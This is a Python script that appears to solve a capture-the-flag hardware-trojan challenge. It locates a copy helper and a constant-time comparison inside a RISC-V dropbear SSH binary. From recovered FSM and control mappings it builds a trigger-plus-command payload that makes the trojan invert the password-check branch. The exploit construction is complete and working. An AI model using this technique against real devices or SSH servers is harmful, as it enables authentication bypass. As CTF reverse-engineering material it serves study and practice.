"""Derive the software anchors and encode the hardware command word."""

import os
import re
import subprocess
from dataclasses import dataclass
from pathlib import Path

from scripts.netlist import RESULTS, read_result, write_result

CHALLENGE_DIR = Path(
    os.environ.get(
        "CHALLENGE_DIR",
        Path.home() / "git/challenges-2020/rev-pwn-hw-Hardware-Trojan",
    )
)
DROPBEAR = CHALLENGE_DIR / "dropbear"


@dataclass(frozen=True)
class Instruction:
    address: int
    mnemonic: str
    operands: str
    text: str


def disassemble(path):
    output = subprocess.run(
        ["riscv64-linux-gnu-objdump", "-d", str(path)],
        check=True,
        text=True,
        capture_output=True,
    ).stdout
    instructions = []
    for line in output.splitlines():
        match = re.match(
            r"\s*([0-9a-f]+):\s+[0-9a-f]+\s+"
            r"([a-z][a-z0-9.]*)\s*(.*?)\s*$",
            line,
        )
        if match:
            address, mnemonic, operands = match.groups()
            instructions.append(
                Instruction(int(address, 16), mnemonic, operands, line)
            )
    return instructions


instructions = disassemble(DROPBEAR)


def windows(mnemonics):
    size = len(mnemonics)
    return [
        instructions[index : index + size]
        for index in range(len(instructions) - size + 1)
        if tuple(
            instruction.mnemonic
            for instruction in instructions[index : index + size]
        )
        == mnemonics
        and all(
            instructions[index + offset + 1].address
            - instructions[index + offset].address
            == 4
            for offset in range(size - 1)
        )
    ]


# Copy helper epilogue: direct call; addw to R; store R at 12(a0); return.
copy_sites = []
for window in windows(("jal", "addw", "sw", "ret")):
    add_operands = window[1].operands.split(",")
    store_operands = window[2].operands.split(",")
    if (
        len(add_operands) == 3
        and add_operands[0] == add_operands[1]
        and len(store_operands) == 2
        and store_operands[0] == add_operands[0]
        and store_operands[1] == "12(a0)"
    ):
        copy_sites.append(window)
if len(copy_sites) != 1:
    raise RuntimeError(f"epílogo de cópia ambíguo: {len(copy_sites)} candidatos")
copy_site = copy_sites[0]
return_pc = copy_site[-1].address

# Constant-time comparison: tmp=a0; end=a0+a2; result=0; loop; return.
compare_sites = []
for window in windows(("mv", "add", "li", "bne", "ret")):
    move = window[0].operands.split(",")
    add = window[1].operands.split(",")
    immediate = window[2].operands.split(",")
    branch = window[3].operands.split(",")
    if (
        len(move) == 2
        and move[1] == "a0"
        and add == ["a2", "a0", "a2"]
        and immediate == ["a0", "0"]
        and len(branch) == 3
        and branch[:2] == [move[0], "a2"]
    ):
        compare_sites.append(window)
if len(compare_sites) != 1:
    raise RuntimeError(
        f"comparador constant-time ambíguo: {len(compare_sites)} candidatos"
    )
compare_site = compare_sites[0]
compare_pc = compare_site[0].address
branch_pc = compare_site[3].address

# One JALR returns from the copy helper; local returns add further events.
jalr_count = 1 + sum(
    instruction.mnemonic == "ret" for instruction in copy_site[1:]
)
relative_pc = compare_pc - return_pc

control = read_result("control_mapping.json")
fsm = read_result("fsm_analysis.json")
count_mapping = {
    int(target): source for target, source in control["count_mapping"].items()
}
pc_mapping = {
    int(target): source for target, source in control["pc_mapping"].items()
}
pc_width = control["pc_width"]
upper_start = control["upper_start"]
upper_source = control["upper_source"]
data_width = control["data_width"]
branch_logic = control["branch_logic"]
invert_states = branch_logic["invert_states"]

if relative_pc & 1:
    raise RuntimeError("o deslocamento de PC não é alinhado")
if not -(1 << (pc_width - 1)) <= relative_pc < (1 << (pc_width - 1)):
    raise RuntimeError("deslocamento não cabe no banco de PC")
if jalr_count >= 1 << len(count_mapping):
    raise RuntimeError("contador de retornos não cabe no banco")
if not invert_states:
    raise RuntimeError("a lógica de branch não possui estado de inversão")

desired_pc = relative_pc & ((1 << pc_width) - 1)
upper_values = {
    (desired_pc >> bit) & 1 for bit in range(upper_start, pc_width)
}
if len(upper_values) != 1:
    raise RuntimeError("offset não é representável pela extensão recuperada")

assignments = {}


def assign(source_bit, value, reason):
    previous = assignments.get(source_bit)
    if previous is not None and previous[0] != value:
        raise RuntimeError(
            f"conflito em word[{source_bit}]: {previous} versus {(value, reason)}"
        )
    assignments[source_bit] = (value, reason)


for target, source in count_mapping.items():
    assign(source, (jalr_count >> target) & 1, f"counter[{target}]")
for target, source in pc_mapping.items():
    assign(source, (desired_pc >> target) & 1, f"pc[{target}]")
assign(upper_source, next(iter(upper_values)), "pc sign extension")

command_value = int.from_bytes(
    bytes([0x40] * ((data_width + 7) // 8)), "little"
)
for source, (value, _) in assignments.items():
    command_value &= ~(1 << source)
    command_value |= value << source
command = command_value.to_bytes((data_width + 7) // 8, "little")
if not all(0x20 <= byte <= 0x7E for byte in command):
    raise RuntimeError(f"o comando inferido não é imprimível: {command!r}")

trigger = (RESULTS / "trigger.txt").read_text().strip().encode("ascii")
payload = trigger + command
(RESULTS / "payload.bin").write_bytes(payload)

entry_conditions = sorted(
    {
        transition["condition"]
        for transition in fsm["transitions"]
        if transition["destination"] in invert_states
        and transition["source"] not in invert_states
    }
)
write_result(
    "payload_analysis.json",
    {
        "addresses": {
            "copy_return": return_pc,
            "compare": compare_pc,
            "branch": branch_pc,
            "relative_pc": relative_pc,
        },
        "jalr_count": jalr_count,
        "command_hex": command.hex(),
        "assignments": {
            str(bit): {"value": value, "reason": reason}
            for bit, (value, reason) in sorted(assignments.items())
        },
        "branch_equation": branch_logic["equation"],
        "inversion_entry_conditions": entry_conditions,
        "payload_hex": payload.hex(),
    },
)

print(f"ELF analisado: {DROPBEAR}")
print(f"retorno do helper de cópia: 0x{return_pc:x}")
print(f"comparador constant-time:    0x{compare_pc:x}")
print(f"branch a inverter:           0x{branch_pc:x}")
print(f"deslocamento relativo:       0x{relative_pc:x} ({relative_pc})")
print(f"contador inferido de JALR:   {jalr_count}")
print(f"comando imprimível:          {command!r}")
print(f"senha/payload:               {payload!r}")

print("\nEncadeamento hardware/software recuperado:")
print("  1. o trigger leva a FSM até o estado que aceita o comando")
print("  2. o comando codifica o contador de retornos e o offset do PC")
print(
    f"  3. após {jalr_count} JALR, {entry_conditions} leva a FSM "
    f"ao estado {invert_states}"
)
print(f"  4. {branch_logic['equation']}")
print(
    f"  5. em 0x{compare_pc:x}, o branch de 0x{branch_pc:x} "
    "é invertido e aceita a senha"
)
print("Artefato: results/payload_analysis.json")
